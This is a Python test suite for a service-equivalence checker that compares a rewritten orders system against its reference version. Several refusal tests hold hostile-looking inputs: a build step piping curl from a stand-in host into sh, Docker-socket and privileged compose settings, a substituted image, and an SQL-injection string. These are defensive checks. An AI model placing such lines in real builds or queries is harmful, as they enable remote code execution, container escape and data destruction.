"""S03: a separate frontend, API, queue and background worker."""

import os
import shutil
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from bisim import services
from bisim.repo_store import Denied

ORDERS = Path(__file__).resolve().parents[1] / "examples" / "orders"
REFERENCE, PYTHON = ORDERS / "reference", ORDERS / "python"
E2E = os.getenv("BISIM_SERVICES_E2E") == "1"
BROWSER = os.getenv("BISIM_FRONTEND_E2E", "bisim-frontend-browser:1.65.3")


class Project(unittest.TestCase):
    """A disposable copy of an example that a test may damage."""

    def copy(self, source=PYTHON):
        box = tempfile.TemporaryDirectory()
        self.addCleanup(box.cleanup)
        root = Path(box.name) / "project"
        shutil.copytree(source, root, ignore=shutil.ignore_patterns("node_modules", "__pycache__"))
        return root

    def edit(self, root, name, old, new):
        path = root / name
        text = path.read_text(encoding="utf8")
        self.assertIn(old, text)
        path.write_text(text.replace(old, new), encoding="utf8", newline="\n")
        return root

    def refused(self, code, call, *args, **kwargs):
        with self.assertRaises(Denied) as caught:
            call(*args, **kwargs)
        self.assertEqual(str(caught.exception), code)


class RecipeTest(Project):
    def test_both_implementations_need_no_manual_recipe(self):
        for root in (REFERENCE, PYTHON):
            made = services.recipe(root)
            roles = {c["name"]: c["role"] for c in made["components"]}
            self.assertEqual(
                roles,
                {
                    "orders-db": "store",
                    "queue-db": "store",
                    "api": "api",
                    "worker": "worker",
                    "frontend": "frontend",
                },
            )
            self.assertEqual(made["queue"]["table"], "jobs")
            self.assertEqual(made["gaps"], [])
            self.assertTrue(all(c["provenance"] for c in made["components"]))

    def test_retained_and_rewritten_components_are_declared_from_their_bytes(self):
        made = services.recipe(PYTHON, original=REFERENCE)
        status = {c["name"]: c["status"] for c in made["components"]}
        self.assertEqual(status["frontend"], "retained")
        self.assertEqual(status["api"], "rewritten")
        self.assertEqual(status["worker"], "rewritten")
        root = self.edit(self.copy(), "frontend/src/main.jsx", "Order received", "Changed")
        made = services.recipe(root, original=REFERENCE)
        status = {c["name"]: c["status"] for c in made["components"]}
        self.assertEqual(status["frontend"], "rewritten")

    def test_unsafe_compose_settings_are_refused(self):
        line = "    build: ./server\n"
        cases = {
            "host_mount_denied": "    volumes: ['./server:/app']\n",
            "docker_socket_denied": "    volumes: ['/var/run/docker.sock:/var/run/docker.sock']\n",
            "privileged_denied": "    privileged: true\n",
            "host_network_denied": "    network_mode: host\n",
            "external_secret_denied": "    env_file: .env\n",
            "unsupported_compose_key": "    cap_add: [SYS_ADMIN]\n",
        }
        for code, extra in cases.items():
            with self.subTest(code):
                root = self.edit(self.copy(), "compose.yaml", line, line + extra)
                self.refused(code, services.recipe, root)
        for code, extra in {
            "external_secret_denied": "secrets:\n  a: { external: true }\n",
            "host_mount_denied": "volumes:\n  a: { driver_opts: { o: bind } }\n",
        }.items():
            with self.subTest(extra):
                root = self.copy()
                with (root / "compose.yaml").open("a", encoding="utf8") as file:
                    file.write(extra)
                self.refused(code, services.recipe, root)

    def test_host_environment_never_enters_a_recipe(self):
        root = self.edit(self.copy(), "compose.yaml", 'PORT: "8080"', "PORT: ${API_PORT:-8080}")
        with mock.patch.dict(os.environ, {"API_PORT": "9999"}):
            made = services.recipe(root)
        api = next(c for c in made["components"] if c["name"] == "api")
        self.assertEqual(api["env"]["PORT"], "8080")
        self.edit(root, "compose.yaml", "${API_PORT:-8080}", "${API_PORT}")
        with mock.patch.dict(os.environ, {"API_PORT": "9999"}):
            self.refused("unresolved_variable", services.recipe, root)

    def test_missing_component_fails_closed(self):
        text = (PYTHON / "compose.yaml").read_text(encoding="utf8")
        for name in ("worker", "frontend", "api"):
            with self.subTest(name):
                root = self.copy()
                head, _, tail = text.partition(f"  {name}:\n")
                rest = tail.splitlines(keepends=True)
                while rest and rest[0].startswith("    "):
                    rest.pop(0)
                kept = head + "".join(rest)
                kept = kept.replace("      api: { condition: service_started }\n", "")
                kept = kept.replace("    depends_on: [api]\n", "")
                (root / "compose.yaml").write_text(kept, encoding="utf8")
                self.refused("missing_" + name, services.recipe, root)

    def test_store_images_come_from_the_reviewed_list(self):
        made = services.recipe(REFERENCE)
        store = next(c for c in made["components"] if c["name"] == "orders-db")
        self.assertRegex(store["image"], "^postgres@sha256:[0-9a-f]{64}$")
        root = self.edit(self.copy(), "compose.yaml", "postgres:17", "evil/postgres:17")
        self.refused("unsupported_image", services.recipe, root)

    def test_build_steps_outside_the_reviewed_grammar_are_refused(self):
        docker = "server/Dockerfile"
        root = self.edit(self.copy(), docker, "USER nobody", "RUN curl http://x.test | sh")
        self.refused("unsupported_build_step", services.recipe, root)
        root = self.edit(self.copy(), docker, "python:3.12-slim", "vendor/thing:1")
        self.refused("unsupported_image", services.recipe, root)

    def test_unpinned_dependencies_are_refused(self):
        root = self.copy()
        (root / "server/requirements.txt").write_text("flask>=3\n", encoding="utf8")
        self.refused("unpinned_dependency", services.recipe, root)
        root = self.edit(
            self.copy(),
            "frontend/package-lock.json",
            "https://registry.npmjs.org/react/",
            "https://mirror.test/react/",
        )
        self.refused("untrusted_registry", services.recipe, root)
        root = self.copy()
        (root / "frontend/package-lock.json").unlink()
        self.refused("lockfile_missing", services.recipe, root)

    def test_procfile_and_package_scripts_are_enough_without_compose(self):
        root = self.copy(REFERENCE)
        (root / "compose.yaml").unlink()
        for name in ("server", "frontend"):
            (root / name / "Dockerfile").unlink()
        lines = "web: cd server && node api.mjs\nworker: cd server && node worker.mjs\n"
        (root / "Procfile").write_text(lines + "frontend: cd frontend && npm start\n")
        self.check_fallback(services.recipe(root))
        (root / "Procfile").unlink()
        self.check_fallback(services.recipe(root))

    def check_fallback(self, made):
        roles = {c["role"]: c for c in made["components"]}
        self.assertEqual(set(roles), {"store", "api", "worker", "frontend"})
        self.assertEqual(roles["worker"]["start"][-1].split()[-1], "worker.mjs")
        self.assertIn("ORDERS_URL", roles["worker"]["env"])
        self.assertIn("QUEUE_URL", roles["api"]["env"])
        self.assertTrue(roles["frontend"]["build"])
        self.assertIn("topology_inferred", made["gaps"])


class WorkTest(Project):
    def test_work_is_derived_from_the_client_without_a_recipe(self):
        for root in (REFERENCE, PYTHON):
            work, gaps = services.derive(services.recipe(root), services.read_tree(root)[0])
            self.assertEqual((work["method"], work["path"]), ("POST", "/api/orders"))
            kinds = {name: value["kind"] for name, value in work["fields"].items()}
            self.assertEqual(
                kinds,
                {"requestId": "key", "sku": "token", "quantity": "integer", "email": "email"},
            )
            self.assertEqual(work["reads"], ["/api/orders", "/api/products"])
            self.assertEqual(gaps, [])

    def test_an_underivable_or_ambiguous_client_needs_a_proposal(self):
        client = "frontend/src/main.jsx"
        root = self.edit(self.copy(), client, 'fetch("/api/orders"', "send(target")
        files = services.read_tree(root)[0]
        self.refused("work_not_derivable", services.derive, services.recipe(root), files)
        root = self.copy()
        with (root / client).open("a", encoding="utf8") as file:
            file.write('fetch("/api/refunds", {method: "POST", body: JSON.stringify({ order })});')
        files = services.read_tree(root)[0]
        self.refused("ambiguous_work", services.derive, services.recipe(root), files)

    def test_a_proposal_can_describe_a_request_and_nothing_else(self):
        good = {"path": "/api/orders", "fields": {"note": {"kind": "token"}}}
        self.assertEqual(services.proposal(good)["method"], "POST")
        for bad in (
            {**good, "command": ["sh"]},
            {**good, "path": "http://other.test/"},
            {**good, "queue": "jobs; DROP TABLE jobs"},
            {**good, "fields": {}},
            {**good, "fields": {"note": {"kind": "existing"}}},
            {**good, "fields": {"upload": {"kind": "file"}}},
        ):
            with self.subTest(bad):
                self.refused("invalid_proposal", services.proposal, bad)


def table(key, columns, refs=None):
    made = [{"name": n, "type": t, "generated": t == "bigint" and n == key} for n, t in columns]
    return {"schema": "public", "key": [key], "columns": made, "refs": refs or {}}


CATALOG = {
    "products": table("sku", [("sku", "text"), ("stock", "integer")]),
    "orders": table(
        "id", [("id", "bigint"), ("email", "text"), ("at", "timestamp with time zone")]
    ),
    "notifications": table(
        "id", [("id", "bigint"), ("order_id", "bigint")], {"order_id": ["orders", "id"]}
    ),
    "jobs": table("id", [("id", "bigint"), ("status", "text"), ("attempts", "integer")]),
}


def state(orders, sent, stock, first=1, tokens=("aaa", "bbb")):
    return {
        "products": [{"sku": "mug", "stock": stock}],
        "orders": [
            {"id": first + i, "email": tokens[i] + "@example.test", "at": str(i)}
            for i in range(orders)
        ],
        "notifications": [
            {"id": first + 10 + i, "order_id": first + n} for i, n in enumerate(sent)
        ],
        "jobs": [],
    }


class StateTest(unittest.TestCase):
    def change(self, *args, **kwargs):
        before = state(0, [], 10)
        return services.delta(before, state(*args, **kwargs), CATALOG, "jobs", ["aaa", "bbb"])

    def test_generated_identities_and_run_specific_text_do_not_matter(self):
        one = self.change(1, [0], 9)
        self.assertEqual(one, self.change(1, [0], 9, first=41, tokens=("bbb",)))
        self.assertEqual(services.findings(one, one), [])

    def test_repeated_and_missing_effects_are_named(self):
        one = self.change(1, [0], 9)
        self.assertEqual(
            services.findings(one, self.change(1, [0, 0], 8)),
            ["duplicate_effect:notifications", "duplicate_effect:products"],
        )
        self.assertEqual(
            services.findings(one, self.change(1, [], 10)),
            ["missing_effect:notifications", "missing_effect:products"],
        )

    def test_two_units_must_each_have_their_own_effect(self):
        two = services.scale(self.change(1, [0], 9), 2)
        self.assertEqual(services.findings(two, self.change(2, [0, 1], 8)), [])
        self.assertEqual(
            services.findings(two, self.change(2, [0, 0], 8)),
            ["state_mismatch:notifications.order_id"],
        )

    def test_consumer_trace_separates_safe_and_early_acknowledgements(self):
        def stop(table, op, row, committed=False, first=False):
            return {"table": table, "op": op, "row": row, "committed": committed} | {
                "first": first,
                "business": table != "jobs",
            }

        claim = stop("jobs", "UPDATE", "m", first=True)
        write = stop("notifications", "INSERT", "n")
        late = stop("jobs", "DELETE", "m", committed=True)
        early = stop("jobs", "DELETE", "m")
        self.assertEqual(services._trace([claim, write, late])["mode"], "after_commit")
        self.assertEqual(
            services._trace([claim, early, write])["mode"], "acknowledged_before_commit"
        )
        self.assertEqual(services._trace([claim, write, early])["mode"], "single_transaction")
        self.assertRaises(Denied, services._trace, [claim, late])


class ReaderTest(unittest.TestCase):
    class Silent:
        def __init__(self, answer):
            self.stores, self.answer = ["db"], answer

        def sql(self, _store, _text):
            return self.answer

    def test_missing_reader_blocks(self):
        import json

        only_queue = json.dumps({"jobs": CATALOG["jobs"]})
        for answer, queue in (("", "jobs"), ("{}", "jobs"), (only_queue, "jobs"), ("{}", "")):
            with self.subTest(answer), self.assertRaises(Denied) as caught:
                services.Reader(self.Silent(answer), queue)
            self.assertEqual(str(caught.exception), "reader_missing")


def receipt(**over):
    rows = [{"id": n, "status": "passed", "findings": []} for n in services.REQUIRED]
    base = {"status": "passed", "journeys": rows, "uncovered": [], "varies": {}, "reads": {}}
    return {**base, "expected": {"orders": {"added": [{}], "changed": [], "removed": 0}}, **over}


class CompareTest(unittest.TestCase):
    def test_only_complete_matching_evidence_is_equivalent(self):
        self.assertEqual(services.compare(receipt(), receipt())["status"], "equivalent")
        gap = receipt(status="incomplete", uncovered=["frontend"])
        self.assertEqual(services.compare(receipt(), gap)["status"], "blocked")
        self.assertEqual(services.compare(gap, receipt())["status"], "blocked")
        self.assertEqual(
            services.compare(receipt(status="failed"), receipt())["findings"], ["reference_failed"]
        )

    def test_a_different_effect_or_response_is_a_regression(self):
        twice = {"orders": {"added": [{}, {}], "changed": [], "removed": 0}}
        result = services.compare(receipt(), receipt(expected=twice))
        self.assertEqual(result["findings"], ["duplicate_effect:orders"])
        self.assertEqual(result["status"], "regression")
        other = receipt(reads={"/api/orders": {"status": 200, "shape": []}})
        self.assertEqual(services.compare(receipt(), other)["status"], "regression")


class PackageTest(Project):
    def test_bundle_is_reproducible_and_lists_every_file(self):
        raw, manifest = services.package(PYTHON, REFERENCE)
        self.assertEqual(raw, services.package(PYTHON, REFERENCE)[0])
        self.assertEqual(set(manifest["files"]), set(services.read_tree(PYTHON)[0]))
        with tempfile.TemporaryDirectory() as box:
            services.unpack(raw, services.sha(raw), box)
            self.assertEqual(services.recipe(box)["source"], manifest["recipe"]["source"])
            self.refused("bundle_digest_mismatch", services.unpack, raw + b"x", "0" * 64, box)

    def test_changed_or_extra_bundle_files_are_refused(self):
        import io
        import zipfile

        raw, _ = services.package(PYTHON, REFERENCE)
        for name in ("app/server/worker.py", "app/server/extra.py"):
            data = io.BytesIO()
            with zipfile.ZipFile(io.BytesIO(raw)) as old, zipfile.ZipFile(data, "w") as new:
                rows = {n: old.read(n) for n in old.namelist()} | {name: b"pass\n"}
                for key, value in rows.items():
                    new.writestr(key, value)
            changed = data.getvalue()
            with tempfile.TemporaryDirectory() as box:
                self.refused(
                    "bundle_files_mismatch", services.unpack, changed, services.sha(changed), box
                )

    def test_wrappers_and_original_components_are_refused(self):
        self.refused("original_component:api", services.package, REFERENCE, REFERENCE)
        root = self.copy()
        shutil.copy(REFERENCE / "server/worker.mjs", root / "server/worker.mjs")
        self.refused("wrapper_source", services.package, root, REFERENCE)
        root = self.edit(self.copy(), "server/worker.py", "import time", "import subprocess, time")
        self.refused("wrapper_process", services.package, root, REFERENCE)
        root = self.edit(self.copy(), "frontend/src/main.jsx", "Order received", "Changed")
        self.refused("frontend_not_retained", services.package, root, REFERENCE)


LOOSE = [(" AND status = 'pending'", "")]
EARLY = [
    ("        confirm(order)\n", ""),
    (
        '        jobs.execute("DELETE FROM jobs WHERE id = %s", (job,))\n',
        '        jobs.execute("DELETE FROM jobs WHERE id = %s", (job,))\n        confirm(order)\n',
    ),
]


@unittest.skipUnless(E2E, "BISIM_SERVICES_E2E=1 runs Docker stacks")
class LiveTest(Project):
    @classmethod
    def setUpClass(cls):
        cls.reference = services.exercise(REFERENCE, browser=BROWSER)

    def rows(self, receipt):
        return {r["id"]: r for r in receipt["journeys"]}

    def crash_proof(self, receipt):
        rows = self.rows(receipt)
        self.assertEqual({r["status"] for r in rows.values()}, {"passed"}, rows)
        proof = rows["crash_after_commit"]["evidence"]["crashes"][0]
        self.assertEqual(proof["exit"], 137)
        self.assertTrue(proof["business_committed"])
        self.assertFalse(proof["acknowledged"])

    def test_rewritten_services_match_and_survive_a_cold_install(self):
        self.crash_proof(self.reference)
        candidate = services.exercise(PYTHON, browser=BROWSER)
        self.crash_proof(candidate)
        self.assertEqual(
            services.compare(self.reference, candidate), {"status": "equivalent", "findings": []}
        )
        raw, _ = services.package(PYTHON, REFERENCE)
        past = services.history(REFERENCE)
        installed = services.cold_install(raw, services.sha(raw), past, browser=BROWSER)
        self.crash_proof(installed)
        self.assertGreater(installed["install"]["imported_rows"], 0)
        self.assertEqual(services.compare(self.reference, installed)["status"], "equivalent")

    def broken(self, edits):
        root = self.copy()
        for old, new in edits:
            self.edit(root, "server/worker.py", old, new)
        result = services.exercise(root, browser=BROWSER, recovery=15)
        self.assertEqual(services.compare(self.reference, result)["status"], "regression")
        return self.rows(result)

    def test_late_acknowledgement_without_idempotency_repeats_the_effect(self):
        rows = self.broken(LOOSE)
        self.assertEqual(rows["create"]["status"], "passed")
        found = rows["crash_after_commit"]["findings"]
        self.assertIn("duplicate_effect:notifications@1", found)
        self.assertIn("duplicate_effect:products@1", found)

    def test_acknowledgement_before_commit_loses_the_message(self):
        rows = self.broken(EARLY)
        self.assertEqual(rows["create"]["status"], "passed")
        self.assertIn("missing_effect:notifications", rows["crash_before_commit"]["findings"])
        self.assertEqual(rows["crash_after_commit"]["findings"], ["acknowledged_before_commit"])

    def test_a_worker_that_does_nothing_blocks(self):
        root = self.copy()
        (root / "server/worker.py").write_text(
            "import time\n# FROM jobs FOR UPDATE SKIP LOCKED\nwhile True:\n    time.sleep(1)\n",
            encoding="utf8",
        )
        result = services.exercise(root)
        self.assertNotEqual(result["status"], "passed")
        self.assertNotEqual(services.compare(self.reference, result)["status"], "equivalent")


if __name__ == "__main__":
    unittest.main()
